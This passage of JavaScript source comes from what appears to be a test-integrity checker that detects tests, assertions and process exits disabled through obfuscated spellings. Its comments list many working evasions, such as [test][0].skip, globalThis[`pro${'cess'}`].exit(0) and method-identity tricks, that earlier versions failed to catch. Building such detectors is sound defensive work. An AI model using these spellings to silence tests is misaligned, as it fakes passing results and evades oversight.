  const scanTemplate = (at) => {
    // Frame stack: template text, or an interpolation
    // with its brace depth and previous significant
    // token (for the regex-vs-division heuristic).
    const stack = [{ template: true }];
    let i = at + 1;
    while (i < segment.length && stack.length > 0) {
      const frame = stack[stack.length - 1];
      const c = segment[i];
      const next = segment[i + 1] || '';
      if (frame.template) {
        if (c === '\\') i += 2;
        else if (c === '`') { stack.pop(); i++; }
        else if (c === '$' && next === '{') {
          stack.push({ depth: 1, prev: '' });
          i += 2;
        } else i++;
        continue;
      }
      if (c === "'" || c === '"') {
        const end = scanString(i, c);
        bodies.push(decodeJsEscapes(segment.slice(i + 1,
          segment[end - 1] === c ? end - 1 : end)));
        i = end;
        frame.prev = 'x';
      } else if (c === '`') {
        const end = scanTemplate(i);
        bodies.push(decodeJsEscapes(segment.slice(i + 1,
          segment[end - 1] === '`' ? end - 1 : end)));
        i = end;
        frame.prev = 'x';
      } else if (c === '/' && next === '/') {
        while (i < segment.length && segment[i] !== '\n') i++;
      } else if (c === '/' && next === '*') {
        const end = segment.indexOf('*/', i + 2);
        i = end === -1 ? segment.length : end + 2;
      } else if (c === '/' &&
          (frame.prev === '' ||
           '(,=:[!&|?{};+-*%<>^~'.includes(frame.prev) ||
           ['return', 'typeof', 'case', 'in', 'of', 'new',
             'delete', 'void', 'instanceof', 'yield',
             'await', 'else', 'do'].includes(frame.prev))) {
        i++;
        let inClass = false;
        while (i < segment.length && segment[i] !== '\n') {
          if (segment[i] === '\\') { i += 2; continue; }
          if (segment[i] === '[') inClass = true;
          else if (segment[i] === ']') inClass = false;
          else if (segment[i] === '/' && !inClass) { i++; break; }
          i++;
        }
        while (i < segment.length && /[a-z]/i.test(segment[i])) {
          i++;
        }
        frame.prev = 'x';
      } else if (c === '{') {
        frame.depth++;
        frame.prev = c;
        i++;
      } else if (c === '}') {
        frame.depth--;
        if (frame.depth === 0) stack.pop();
        else frame.prev = c;
        i++;
      } else if (/[A-Za-z_$]/.test(c)) {
        let j = i;
        while (j < segment.length && /[\w$]/.test(segment[j])) {
          j++;
        }
        frame.prev = segment.slice(i, j);
        i = j;
      } else {
        if (!/\s/.test(c)) frame.prev = c;
        i++;
      }
    }
    return i;
  };
  let i = 0;
  while (i < segment.length) {
    const c = segment[i];
    if (c === "'" || c === '"') {
      const end = scanString(i, c);
      bodies.push(decodeJsEscapes(segment.slice(i + 1,
        segment[end - 1] === c ? end - 1 : end)));
      i = end;
    } else if (c === '`') {
      // Outer body first, then nested bodies collected
      // during the scan (insertion order preserved by
      // splicing the outer body at the scan's start).
      const at = bodies.length;
      const end = scanTemplate(i);
      bodies.splice(at, 0, decodeJsEscapes(segment.slice(
        i + 1, segment[end - 1] === '`' ? end - 1 : end)));
      i = end;
    } else {
      i++;
    }
  }
  return bodies;
}

// Round-22 متوسط: the joined value of every literal
// token in a source segment, in textual order, with
// template interpolations that are themselves literal
// expressions folded in — globalThis[`pro${'cess'}`]
// reads back as process, exactly like the composite
// 'pro' + 'cess' spelling. Null when a template
// interpolation is not a literal expression (the key
// is spelled at runtime; templateCouldSpell below is
// the could-spell check for that shape) or when the
// segment carries no literal at all. Non-literal text
// around the tokens (a receiver, brackets, '+') is
// ignored, so a whole match segment can be passed.
function literalPartsValue(segment) {
  let i = 0;
  const skipWs = () => {
    while (i < segment.length && /\s/.test(segment[i])) i++;
  };
  const parseString = (quote) => {
    i++;
    let raw = '';
    while (i < segment.length) {
      const c = segment[i];
      if (c === '\\') {
        raw += segment.slice(i, i + 2);
        i += 2;
      } else if (c === quote) {
        i++;
        return decodeJsEscapes(raw);
      } else if (c === '\n') {
        return null;
      } else {
        raw += c;
        i++;
      }
    }
    return null;
  };
  const parseTemplate = () => {
    i++;
    let out = '';
    let raw = '';
    while (i < segment.length) {
      const c = segment[i];
      if (c === '\\') {
        raw += segment.slice(i, i + 2);
        i += 2;
      } else if (c === '`') {
        i++;
        return out + decodeJsEscapes(raw);
      } else if (c === '$' && segment[i + 1] === '{') {
        out += decodeJsEscapes(raw);
        raw = '';
        i += 2;
        const inner = parseExpr();
        if (inner === null) return null;
        skipWs();
        if (segment[i] !== '}') return null;
        i++;
        out += inner;
      } else {
        raw += c;
        i++;
      }
    }
    return null;
  };
  const parseTerm = () => {
    skipWs();
    const c = segment[i];
    if (c === "'" || c === '"') return parseString(c);
    if (c === '`') return parseTemplate();
    if (c === '(') {
      i++;
      const inner = parseExpr();
      if (inner === null) return null;
      skipWs();
      if (segment[i] !== ')') return null;
      i++;
      return inner;
    }
    return null;
  };
  const parseExpr = () => {
    let value = parseTerm();
    if (value === null) return null;
    for (;;) {
      skipWs();
      if (segment[i] !== '+') return value;
      i++;
      const next = parseTerm();
      if (next === null) return null;
      value += next;
    }
  };
  let value = '';
  let found = false;
  while (i < segment.length) {
    const c = segment[i];
    if (c === "'" || c === '"' || c === '`') {
      const part = c === '`' ? parseTemplate()
        : parseString(c);
      if (part === null) return null;
      value += part;
      found = true;
    } else {
      i++;
    }
  }
  return found ? value : null;
}

// A leading literal/concatenation chain in a source
// segment ('sk' + 'ip', "skip", `todo`), decoded and
// joined, or null when the segment does not start with
// a literal. Template interpolations make it null: the
// value is not a compile-time literal.
function leadingLiteralValue(segment) {
  const span = leadingLiteralSpan(segment);
  return span === null ? null : span.value;
}

// Same chain, with the offset just past its last
// literal, so a caller can read what follows the value
// (the ')' of a require call, a terminator, a member).
function leadingLiteralSpan(segment) {
  const lit = /^\s*(?:'((?:\\[\s\S]|[^'\\])*)'|"((?:\\[\s\S]|[^"\\])*)"|`((?:\\[\s\S]|[^`\\])*)`)/;
  let rest = segment;
  let value = '';
  let first = true;
  for (;;) {
    const m = lit.exec(rest);
    if (!m) {
      return first ? null
        : { value, end: segment.length - rest.length };
    }
    const body = m[1] !== undefined ? m[1]
      : m[2] !== undefined ? m[2] : m[3];
    if (body.includes('${')) return null;
    value += decodeJsEscapes(body);
    first = false;
    rest = rest.slice(m[0].length);
    const plus = /^\s*\+\s*/.exec(rest);
    if (!plus) {
      return { value, end: segment.length - rest.length };
    }
    rest = rest.slice(plus[0].length);
    if (!/^['"`]/.test(rest)) return null;
  }
}

// Round-17 متوسط CI 1/2: the module of the require call
// whose 'require' sits at offset `at` in stripped code,
// read as a composite literal value — require('node:' +
// 'vm') is node:vm, not 'node:' — with the offset just
// past the call's ')'. Null when the argument is not a
// pure literal/concatenation chain (a dynamic require,
// unreviewed indirection in tests/).
function requireCallModule(code, source, at) {
  const open = /^require\s*\(/.exec(code.slice(at, at + 40));
  if (!open) return null;
  const argAt = at + open[0].length;
  const span = leadingLiteralSpan(source.slice(argAt));
  if (span === null) return null;
  const close = /^\s*\)/.exec(
    source.slice(argAt + span.end, argAt + span.end + 40));
  if (!close) return null;
  return {
    mod: span.value,
    end: argAt + span.end + close[0].length
  };
}

// Round-16: a template literal used as a key can spell
// a disabling word around its interpolations
// (o[`sk${'ip'}`], o[`${x}kip`], o[`s${x}p`]). The
// static parts must embed in the target word in order,
// the first as a prefix and the last as a suffix; a
// template with no static text at all is just a variable
// key, which stays inside the documented bound.
// Round-17 متوسط CI 3: the split is nesting- and
// string-aware inside ${…} — o[`sk${'}' && ''}ip`]
// cut at the '}' inside the string under the old
// /\$\{[^}]*\}/ split and passed while skipping.
function templateStaticParts(body) {
  const parts = [];
  let current = '';
  let i = 0;
  // Skip a quoted string starting at i (quote char at i).
  const skipString = (quote) => {
    i++;
    while (i < body.length) {
      if (body[i] === '\\') { i += 2; continue; }
      if (body[i] === quote) { i++; return; }
      if (quote !== '`' && body[i] === '\n') return;
      if (quote === '`' && body[i] === '$' &&
          body[i + 1] === '{') {
        i += 2;
        skipInterpolation();
        continue;
      }
      i++;
    }
  };
  // Skip one ${…} body: i sits just past '${'; consume
  // through the matching '}', honouring nested braces,
  // strings, nested templates, comments and regexes.
  const skipInterpolation = () => {
    let depth = 1;
    let prev = ''; // last significant char or word
    while (i < body.length && depth > 0) {
      const c = body[i];
      const next = body[i + 1] || '';
      if (c === "'" || c === '"' || c === '`') {
        skipString(c);
        prev = 'x';
      } else if (c === '/' && next === '/') {
        while (i < body.length && body[i] !== '\n') i++;
      } else if (c === '/' && next === '*') {
        const end = body.indexOf('*/', i + 2);
        i = end === -1 ? body.length : end + 2;
      } else if (c === '/' &&
          (prev === '' ||
           '(,=:[!&|?{};+-*%<>^~'.includes(prev) ||
           ['return', 'typeof', 'case', 'in', 'of', 'new',
             'delete', 'void', 'instanceof', 'yield',
             'await', 'else', 'do'].includes(prev))) {
        // Regex literal: to the closing unescaped '/'
        // outside a character class.
        i++;
        let inClass = false;
        while (i < body.length && body[i] !== '\n') {
          if (body[i] === '\\') { i += 2; continue; }
          if (body[i] === '[') inClass = true;
          else if (body[i] === ']') inClass = false;
          else if (body[i] === '/' && !inClass) { i++; break; }
          i++;
        }
        while (i < body.length && /[a-z]/i.test(body[i])) i++;
        prev = 'x';
      } else if (c === '{') {
        depth++;
        prev = c;
        i++;
      } else if (c === '}') {
        depth--;
        prev = c;
        i++;
      } else if (/[A-Za-z_$]/.test(c)) {
        let j = i;
        while (j < body.length && /[\w$]/.test(body[j])) j++;
        prev = body.slice(i, j);
        i = j;
      } else {
        if (!/\s/.test(c)) prev = c;
        i++;
      }
    }
  };
  while (i < body.length) {
    if (body[i] === '\\') {
      current += body.slice(i, i + 2);
      i += 2;
    } else if (body[i] === '$' && body[i + 1] === '{') {
      parts.push(current);
      current = '';
      i += 2;
      skipInterpolation();
    } else {
      current += body[i];
      i++;
    }
  }
  parts.push(current);
  return parts;
}

function templateCouldSpell(body, targets) {
  if (!body.includes('${')) return false;
  const parts = templateStaticParts(body);
  if (parts.every((part) => part === '')) return false;
  return targets.some((target) => {
    let pos = 0;
    for (let i = 0; i < parts.length; i++) {
      const part = parts[i];
      if (part === '') continue;
      const at = target.indexOf(part, pos);
      if (at === -1) return false;
      if (i === 0 && at !== 0) return false;
      if (i === parts.length - 1 &&
          at + part.length !== target.length) return false;
      pos = at + part.length;
    }
    return true;
  });
}

function templateCouldSpellDisable(body) {
  return templateCouldSpell(body, ['skip', 'todo', 'only']);
}

// Round-22 متوسط: a bracket key in a source segment
// spells `target` exactly (literal, composite, or
// template with literal interpolations —
// globalThis[`pro${'cess'}`]) or could spell it around
// a runtime interpolation (globalThis[`pro${x}cess`],
// the templateCouldSpell shape the bracket-key scan
// already bans for skip/exit keys).
function literalKeyMatches(segment, target) {
  return literalPartsValue(segment) === target ||
    literalBodies(segment)
      .some((b) => templateCouldSpell(b, [target]));
}

// Index of the bracket closing the one at openIdx in
// stripped code (strings/comments already blanked, so
// every bracket left is structural), or text.length.
function balancedEnd(text, openIdx) {
  const pairs = { '(': ')', '[': ']', '{': '}' };
  const stack = [pairs[text[openIdx]]];
  for (let i = openIdx + 1; i < text.length; i++) {
    const c = text[i];
    if (pairs[c]) stack.push(pairs[c]);
    else if (c === stack[stack.length - 1]) {
      stack.pop();
      if (stack.length === 0) return i;
    }
  }
  return text.length;
}

// Split on top-level commas, keeping each entry's
// offset so a stripped-code entry can be read back in
// the source at the same position.
function splitTopLevel(text) {
  const entries = [];
  let depth = 0;
  let start = 0;
  for (let i = 0; i < text.length; i++) {
    const c = text[i];
    if (c === '(' || c === '[' || c === '{') depth++;
    else if (c === ')' || c === ']' || c === '}') depth--;
    else if (c === ',' && depth === 0) {
      entries.push({ text: text.slice(start, i), at: start });
      start = i + 1;
    }
  }
  entries.push({ text: text.slice(start), at: start });
  return entries.filter((e) => e.text.trim() !== '');
}

// Round-23 متوسط: receiver wrapping generalized.
// Round 22 enumerated ((x)) / [x][0] / (0,x) in the
// wrapName pattern, and the adjacent compositions
// walked past it: [test,][0].skip, [0,test][1].skip,
// ([test])[0].skip, (0,[test][0]).skip,
// (test||test).skip, [test].at(0)/pop()/shift()/
// slice(0)[0].skip, [assert,][0].ok =, ((assert
// .strict)).ok =, [Object.assign][0](assert, …),
// [process,][0].exit(0), [require('node:process')]
// [0].exit(0), [globalThis['Object']][0].assign(…)
// and globalThis[['process'][0]].exit(0) all disabled
// a test/assert/process while the gate stayed green.
// Instead of enumerating each composition in every
// scan's pattern, unwrap them once here: a wrapped
// value is replaced by the value itself, blanking
// the wrap characters with spaces so every offset
// (and therefore every source read-back at an
// offset) is preserved, and the pass repeats to a
// fixpoint so compositions of compositions unwrap
// too. The forms are the value-preserving ones: a
// parenthesized atom/member chain, a comma
// expression's last element, a logical/ternary
// expression whose branches are the same atom (or
// the same/dangerous root), and an element selected
// out of an array literal (index, at, pop, shift,
// slice/flat/concat/toReversed then a selection,
// spread of an array literal, Array.of/from). The
// selected element is the one the runtime selects —
// [foo, assert][0] unwraps to foo, [assert, 'x']
// .pop() to the blanked literal — so a legitimate
// read ([process,][0].platform, [Object.assign][0]
// ({}, …), ((opts)).timeout = 1000) unwraps to the
// same legitimate read and stays clean, while the
// disabling member/assignment/call after it is read
// by the scans below exactly as if spelled bare.
// Call parentheses, arrow parameters, control-flow
// parentheses and member brackets (arr[0][1],
// o[test][0]) are not wraps and are left alone;
// a renamed/parameter/Proxy carrier stays inside
// the documented dataflow bound.
// Round-24 متوسط: the adjacent spellings of those
// same wraps — an index/at argument spelled as
// another literal of the same value ([test][0.0],
// [test]['0'], [test].at('0')), a logical/ternary
// wrap whose literal operand/condition decides the
// branch ((0||test), (1&&test), (null??test),
// (2?test:foo)), extraction by reverse/splice/
// toSpliced ([test].reverse()[0], [test].splice(0)
// [0]), and extraction out of an object literal
// (({0:test})[0], ({a:test}).a) — all disabled a
// test while the gate stayed green. Literal values
// are therefore evaluated as the runtime evaluates
// them (a string index selects only its canonical
// spelling, at() truncates ToNumber of its literal,
// splice/toSpliced keep their real removed/copied
// elements, so [test].toSpliced(0)[0] and
// (0&&test).skip, which select 0/undefined and
// throw rather than disable, stay green), and a
// selected value that is not a plain atom/literal
// is re-parenthesized in the unwrapped text so a
// following .skip binds to the whole value, never
// to its last operand.
// Round-25 متوسط 1: the next sisters — extraction
// by sort/toSorted/copyWithin/with/fill and by
// iterator (entries().next().value[1],
// values().next().value), a compound literal index
// ([test][1-1], [test][true?0:1]), and a typeof
// condition on a pinned binding
// ((typeof test==='function'&&test).skip) — read
// with the same real semantics and the same
// precision: a selection landing on 0/'x'/foo, and
// the throwing spellings ([test]['+0'],
// [test].toSpliced(0)[0]), stay green.
// Round-26 متوسط: the next sisters — a literal
// container built in place and selected from
// (Object.fromEntries([[0,test]])[0],
// Object.assign([],[test])[0] and its object-target
// kin, new Map([[0,test]]).get(0)), a literal
// conversion index ([test][String(0)],
// [test][Number('0')], [test][`${0}`],
// [test][(0).toString()], [test][[0].join('')],
// [test]['x0'.slice(1)], [test].at(String(0))), and
// typeof on a name declared nowhere in the file
// ([test][typeof zzzUndeclared==='undefined'?0:1],
// (typeof zzzUndeclared==='undefined'&&test)) — all
// disabled a test while the gate stayed green. The
// container is read with its real merge/selection
// semantics (a later entry overrides, a selection
// landing on foo/'x' stays green, every non-selected
// entry must be inert to blank), a conversion of a
// literal is evaluated as the runtime evaluates it
// (only while the conversion name is not shadowed
// by a declaration in the file), and typeof of a
// bare name is the literal 'undefined' only when
// the name is declared nowhere in the whole file
// and is no Node global — the gate reads the whole
// file, so it can check exactly that.
// Object.values/Object.entries stay inside the
// documented dataflow bound, unflagged.
// Round-28 متوسط: the three literal spellings
// round 27 left — spreading/Array.from-ing a
// literal [Symbol.iterator]() call
// ([...[test][Symbol.iterator]()][0], while
// [...[test].values()][0] and the .next().value
// form already unwrapped), iterator-helper
// toArray() on a literal iterator
// ([test].values().toArray()[0],
// new Map([[0,test]]).values().toArray()[0],
// [test].entries().toArray()[0][1]), and literal
// method-shorthand identity
// (({m(){return test;}}).m(), class C{ m(){
// return test;} } new C().m(), the static twin
// C.m(), while arrow/function/getter identity
// already unwrapped) — on test and its
// assert/process kin alike. Each unwraps to the
// value it evaluates to, with the same precision:
// a selection landing on foo, the entries index
// half, a keys() value, an uncalled method, an
// async method (its call is a Promise) and a
// plain-array toArray (no such method; it throws)
// stay green, and the documented dataflow bound
// is unchanged — Object.values/entries/keys, a
// carrier aliased through a variable/parameter,
// Proxy, and callback extraction stay unflagged.
// Round-29 متوسط: the direct sisters of that
// method identity, judged by one identity reading
// here instead of form by form (the offline and
// contracts gates already read several of them):
// a class field holding an arrow/function
// (instance and static), a quoted-name class
// method, a private method reached through a
// public wrapper (this.#m()), literal class
// inheritance, identity through a literal
// prototype (Object.create/Object.setPrototypeOf
// of a literal object, C.prototype.m = … before
// the use), .bind on a literal identity method,
// and an awaited async identity (await on an
// async method call, await Array.fromAsync of a
// literal array) — on the skip/assert/process
// paths alike. The same precision holds: a foo
// twin of every form, an unawaited async method
// (its call is a Promise and .skip on it throws),
// a plain-array toArray, and the documented
// dataflow bound (Object.values/entries/keys, a
// carrier aliased through a variable/parameter,
// Proxy, callback extraction) stay green.
// Round-30 متوسط: the next direct sisters, read
// by the same identity precedence instead of form
// by form — a static block assigning the identity
// (C.m / this.m / C.prototype.m), a modelled
// constructor (this.m arrow, a returned object
// literal), super.m() through a wrapper, a
// __proto__ literal method, descriptor values
// (Object.create descriptors, defineProperty/
// defineProperties/assign on a prototype), a
// function-constructor (prototype assignment,
// this.m, C.prototype = {…} replacement), an
// instance prototype read in place
// (setPrototypeOf on an instance,
// Object.create((class{…}).prototype),
// Object.getPrototypeOf(new (class{…}))), awaited
// Promise.all/race/any over a literal, and the
// riding literal-key Object.groupBy /
// identity-mapper Array.fromAsync — on the
// skip/assert/process paths alike, with the same
// foo-twin / unawaited / dataflow-bound precision.
// The class-field options instance and
// process.exit neutralized by Object mutation
// are judged in jsDisableProblems below.
// Round-31 متوسط: the literal sisters of the
// round-30 forms, through one shared assignment/
// identity reader instead of form by form —
// logical (??=/||=/&&=, decided against the
// member the runtime currently selects),
// destructuring, and literal-control (if/try/
// loop/switch/ternary/comma) assignments in a
// static block, a modelled constructor, and at
// top level; a constructor returning a built
// container (Object.assign/create/define*/
// setPrototypeOf/freeze/fromEntries/
// getPrototypeOf, an instance, or the identity
// itself as the prototype value, so new C().skip
// reads test.skip); super/this in bracket and
// template spelling; a tagged template whose tag
// is the identity function (parameters included,
// a parameter reference refusing); awaited
// Promise.try; and Array.fromAsync with the
// async identity mapper — on the skip/assert/
// process paths alike, with foo-twin, skip=false,
// unawaited, and dataflow-bound precision. The
// documented bounds stay: a constructor with a
// parameter or an unmodelled extra statement and
// an unknown-condition override (which member
// runs is then dataflow). Round-32 متوسط: the
// template-interpolation gap recorded here in
// round 31 is closed in stripJsNonCode itself
// (interpolation stays code), with the direct
// identity sisters that round left — a private
// static through C.#m(), super in a __proto__
// object literal, ((x) => x).apply(null, [test]),
// and (test?.valueOf()) — read by the same
// identity readers below. Round-33 متوسط: the
// two literal identity channels that round left
// — a tagged template whose tag returns one of
// its interpolations (((s, ...v) => v[0]) with
// the interpolation as the receiver, its method/
// static/bind/awaited-async/getter kin alike),
// read as the parameter identity it is (the tag
// call's argument list is the strings array plus
// the interpolations), and Array.prototype.*
// .call/apply/bind on a literal array
// (Array.prototype.at.call([test], 0),
// Array.prototype.slice.call([test])[0], the
// pop/shift/concat/flat/iterator kin alike),
// rewritten to the direct [test].at(0) spelling
// the extraction reader already judges — on the
// skip/todo/assert/process paths alike, with
// foo-twin precision and the documented dataflow
// bound unchanged (Object.values/entries, a
// callback extraction like [test].map(x => x)
// or Array.prototype.map.call([test], x => x),
// and a carrier aliased through a variable stay
// green).
function unwrapJsWraps(text, sourceText) {
  // Snapshot for the declaration scan below: `text`
  // is rewritten pass by pass, and a name's
  // declaration must be judged on the file as
  // written. Strings/comments/regexes are already
  // blanked in it, so decoding escapes here only
  // un-escapes code identifiers (const zzz\u0055…).
  const declaredScanText = decodeJsEscapes(text);
  const ATOM = /^[A-Za-z_$][\w$]*(?:\s*(?:\?\.\s*|\.\s*)[A-Za-z_$][\w$]*|\s*(?:\?\.)?\s*\[(?:\s|\+|\(|\)|\d)*\]|\s*(?:\?\.)?\s*\((?:\s|\+)*\))*$/;
  const isAtom = (s) => {
    const t = s.trim();
    return ATOM.test(t) || /^\d+(?:\.\d+)?$/.test(t) ||
      /^[\s+()]+$/.test(s);
  };
  const rootOf = (s) =>
    (s.trim().match(/^[A-Za-z_$][\w$]*/) || [])[0] || '';
  const DANGER_ROOTS = new Set([
    'test', 'it', 'describe', 'suite', 't', 'assert',
    'process', 'Object', 'Reflect', 'require',
    'globalThis', 'global'
  ]);
  const PREV_ALLOW = new Set([
    'return', 'typeof', 'void', 'delete', 'new', 'in',
    'of', 'instanceof', 'case', 'throw', 'yield',
    'await', 'else', 'do', 'extends'
  ]);
  const PREV_EXCLUDE = new Set([
    'if', 'for', 'while', 'switch', 'catch', 'with',
    'function', 'import'
  ]);
  const prevInfo = (at) => {
    let i = at - 1;
    while (i >= 0 && /\s/.test(text[i])) i--;
    if (i < 0) return { char: '', word: '' };
    let start = i;
    while (start >= 0 && /[\w$]/.test(text[start])) start--;
    const word = text.slice(start + 1, i + 1);
    return { char: text[i],
      word: /^[A-Za-z_$]/.test(word) ? word : '' };
  };
  const matchMap = () => {
    const pairs = { '(': ')', '[': ']', '{': '}' };
    const stack = [];
    const matches = new Map();
    for (let i = 0; i < text.length; i++) {
      const c = text[i];
      if (pairs[c]) stack.push([c, i]);
      else if (c === ')' || c === ']' || c === '}') {
        const top = stack[stack.length - 1];
        if (top && pairs[top[0]] === c) {
          stack.pop();
          matches.set(top[1], i);
          matches.set(i, top[1]);
        }
      }
    }
    return matches;
  };
  // Split on top-level commas, preserving holes and
  // blanked-literal elements (splitTopLevel drops
  // both, which would shift element positions).
  const splitParts = (inside, base) => {
    const parts = [];
    let depth = 0;
    let start = 0;
    for (let i = 0; i < inside.length; i++) {
      const c = inside[i];
      if (c === '(' || c === '[' || c === '{') depth++;
      else if (c === ')' || c === ']' || c === '}') depth--;
      else if (c === ',' && depth === 0) {
        parts.push({ text: inside.slice(start, i),
          at: base + start });
        start = i + 1;
      }
    }
    parts.push({ text: inside.slice(start),
      at: base + start });
    return parts;
  };
  const isHole = (part) => part.text.trim() === '' &&
    (sourceText
      ? sourceText.slice(part.at,
          part.at + part.text.length).trim() === ''
      : part.text.length <= 1);
  const elementList = (inside, base) => {
    if (inside.length === 0) return [];
    const parts = splitParts(inside, base);
    // A trailing comma adds no element: [x,] has
    // length 1, [x,,] length 2 with a hole last.
    if (parts.length > 1 && isHole(parts[parts.length - 1])) {
      parts.pop();
    }
    return parts;
  };
  const keepSpan = (part) => {
    if (part.text.trim() === '') {
      // A blanked literal element: keep its spaces.
      return { start: part.at,
        end: part.at + part.text.length };
    }
    const lead = part.text.length -
      part.text.trimStart().length;
    return { start: part.at + lead,
      end: part.at + part.text.trimEnd().length };
  };
  // The source text of a part (strings/templates are
  // blanked in `text`, read back at the same offset),
  // or null on the decoded pass where offsets moved.
  const partSource = (part) => sourceText
    ? sourceText.slice(part.at, part.at + part.text.length)
    : null;
  // Round-26 متوسط: every name declared anywhere in
  // the file — var/let/const declarators (pattern
  // bindings only, never initializer references),
  // function/class names and parameters, arrow and
  // method parameters, catch bindings, import
  // bindings, and bare assignments (a sloppy-mode
  // assignment creates the global typeof would then
  // see). Whole-file, any scope: a declaration in a
  // dead scope still refuses the typeof/conversion
  // reading, which is the conservative direction —
  // a mere reference, a property name, or a spelling
  // inside a string/comment (blanked in the scan
  // text) declares nothing and refuses nothing.
  const GLOBAL_NAMES = new Set([
    'globalThis', 'global', 'console', 'process',
    'Buffer', 'require', 'module', 'exports',
    '__dirname', '__filename', 'setTimeout',
    'clearTimeout', 'setInterval', 'clearInterval',
    'setImmediate', 'clearImmediate', 'queueMicrotask',
    'structuredClone', 'atob', 'btoa', 'performance',
    'fetch', 'crypto', 'navigator', 'Math', 'JSON',
    'Reflect', 'Proxy', 'Symbol', 'BigInt', 'Number',
    'String', 'Boolean', 'Array', 'Object', 'Function',
    'RegExp', 'Error', 'AggregateError', 'EvalError',
    'RangeError', 'ReferenceError', 'SyntaxError',
    'TypeError', 'URIError', 'Map', 'Set', 'WeakMap',
    'WeakSet', 'WeakRef', 'Promise', 'Date', 'Intl',
    'URL', 'URLSearchParams', 'URLPattern',
    'TextEncoder', 'TextDecoder', 'TextEncoderStream',
    'TextDecoderStream', 'AbortController',
    'AbortSignal', 'ArrayBuffer', 'SharedArrayBuffer',
    'DataView', 'Atomics', 'WebAssembly', 'Iterator',
    'AsyncDisposableStack', 'DisposableStack',
    'SuppressedError', 'FinalizationRegistry',
    'Float16Array', 'Float32Array', 'Float64Array',
    'Int8Array', 'Int16Array', 'Int32Array',
    'Uint8Array', 'Uint8ClampedArray', 'Uint16Array',
    'Uint32Array', 'BigInt64Array', 'BigUint64Array',
    'Blob', 'File', 'FormData', 'Headers', 'Request',
    'Response', 'WebSocket', 'Event', 'EventTarget',
    'CustomEvent', 'MessageChannel', 'MessagePort',
    'MessageEvent', 'BroadcastChannel', 'CloseEvent',
    'DOMException', 'Crypto', 'CryptoKey',
    'SubtleCrypto', 'Performance', 'PerformanceEntry',
    'PerformanceMark', 'PerformanceMeasure',
    'PerformanceObserver', 'PerformanceObserverEntryList',
    'PerformanceResourceTiming', 'Navigator',
    'ReadableStream', 'WritableStream',
    'TransformStream', 'ReadableStreamDefaultReader',
    'WritableStreamDefaultWriter',
    'TransformStreamDefaultController',
    'ByteLengthQueuingStrategy',
    'CountQueuingStrategy', 'CompressionStream',
    'DecompressionStream', 'parseInt', 'parseFloat',
    'isNaN', 'isFinite', 'decodeURI',
    'decodeURIComponent', 'encodeURI',
    'encodeURIComponent', 'escape', 'unescape', 'eval',
    'undefined', 'NaN', 'Infinity'
  ]);
  let declaredNamesCache = null;
  const declaredNames = () => {
    if (declaredNamesCache) return declaredNamesCache;
    const src = declaredScanText;
    const names = new Set();
    declaredNamesCache = names;
    const pairs = { '(': ')', '[': ']', '{': '}' };
    const match = new Map();
    const stack = [];
    for (let i = 0; i < src.length; i++) {
      const c = src[i];
      if (pairs[c]) stack.push([c, i]);
      else if (c === ')' || c === ']' || c === '}') {
        const top = stack[stack.length - 1];
        if (top && pairs[top[0]] === c) {
          stack.pop();
          match.set(top[1], i);
          match.set(i, top[1]);
        }
      }
    }
    // Index of a top-level character (a default-value
    // '=' that is no comparison/arrow, a pattern ':'),
    // or -1.
    const topLevelAt = (s, target) => {
      let depth = 0;
      for (let i = 0; i < s.length; i++) {
        const c = s[i];
        if (c === '(' || c === '[' || c === '{') depth++;
        else if (c === ')' || c === ']' || c === '}') {
          depth--;
        } else if (depth === 0 && c === target) {
          if (target === '=' &&
              (s[i + 1] === '=' || s[i + 1] === '>' ||
               '=!<>+-*/%&|^'.includes(s[i - 1] || ''))) {
            continue;
          }
          return i;
        }
      }
      return -1;
    };
    const bindingNames = (pattern, depth) => {
      if ((depth || 0) > 8) return;
      let s = pattern.trim();
      if (s.startsWith('...')) s = s.slice(3).trim();
      const eq = topLevelAt(s, '=');
      if (eq !== -1) s = s.slice(0, eq).trim();
      if (/^[A-Za-z_$][\w$]*$/.test(s)) {
        names.add(s);
        return;
      }
      if ((s[0] === '[' || s[0] === '{') &&
          s[s.length - 1] === pairs[s[0]]) {
        for (const entry of
            splitParts(s.slice(1, -1), 0)) {
          const entryText = entry.text.trim();
          if (entryText === '') continue;
          if (s[0] === '{' &&
              !entryText.startsWith('...')) {
            const colon = topLevelAt(entryText, ':');
            bindingNames(colon === -1
              ? entryText
              : entryText.slice(colon + 1),
              (depth || 0) + 1);
          } else {
            bindingNames(entryText, (depth || 0) + 1);
          }
        }
      }
    };
    const paramNames = (params) => {
      if (params.trim() === '') return;
      for (const part of splitParts(params, 0)) {
        bindingNames(part.text, 0);
      }
    };
    // var/let/const declarator lists.
    for (const m of src.matchAll(/\b(?:const|let|var)\b/g)) {
      let i = m.index + m[0].length;
      for (;;) {
        while (i < src.length && /\s/.test(src[i])) i++;
        const ident = /^[A-Za-z_$][\w$]*/
          .exec(src.slice(i, i + 128));
        if (ident) {
          names.add(ident[0]);
          i += ident[0].length;
        } else if (src[i] === '[' || src[i] === '{') {
          const close = match.get(i);
          if (close === undefined) break;
          bindingNames(src.slice(i, close + 1), 0);
          i = close + 1;
        } else break;
        // Skip the initializer (or the of/in tail) to
        // the next top-level declarator.
        let depth = 0;
        let next = false;
        while (i < src.length) {
          const c = src[i];
          if (c === '(' || c === '[' || c === '{') depth++;
          else if (c === ')' || c === ']' || c === '}') {
            if (depth === 0) break;
            depth--;
          } else if (depth === 0 && c === ',') {
            i++;
            next = true;
            break;
          } else if (depth === 0 && c === ';') break;
          i++;
        }
        if (!next) break;
      }
    }
    // Function names + parameters, class names.
    for (const m of src.matchAll(
        /\bfunction\s*\*?\s*([A-Za-z_$][\w$]*)?\s*\(/g)) {
      if (m[1]) names.add(m[1]);
      const open = m.index + m[0].length - 1;
      const close = match.get(open);
      if (close !== undefined) {
        paramNames(src.slice(open + 1, close));
      }
    }
    for (const m of src.matchAll(
        /\bclass\s+([A-Za-z_$][\w$]*)/g)) {
      if (m[1] !== 'extends') names.add(m[1]);
    }
    for (const m of src.matchAll(/\bcatch\s*\(/g)) {
      const open = m.index + m[0].length - 1;
      const close = match.get(open);
      if (close !== undefined) {
        bindingNames(src.slice(open + 1, close), 0);
      }
    }
    // Import bindings (dynamic import() declares
    // nothing; import.meta neither).
    for (const m of src.matchAll(/\bimport\b/g)) {
      let i = m.index + m[0].length;
      while (i < src.length && /\s/.test(src[i])) i++;
      if (src[i] === '(' || src[i] === '.') continue;
      const semi = src.indexOf(';', i);
      const clause = src.slice(i,
        semi === -1 ? i + 512 : Math.min(semi, i + 512));
      const named = /\{([\s\S]*?)\}/.exec(clause);
      if (named) {
        for (const entry of named[1].split(',')) {
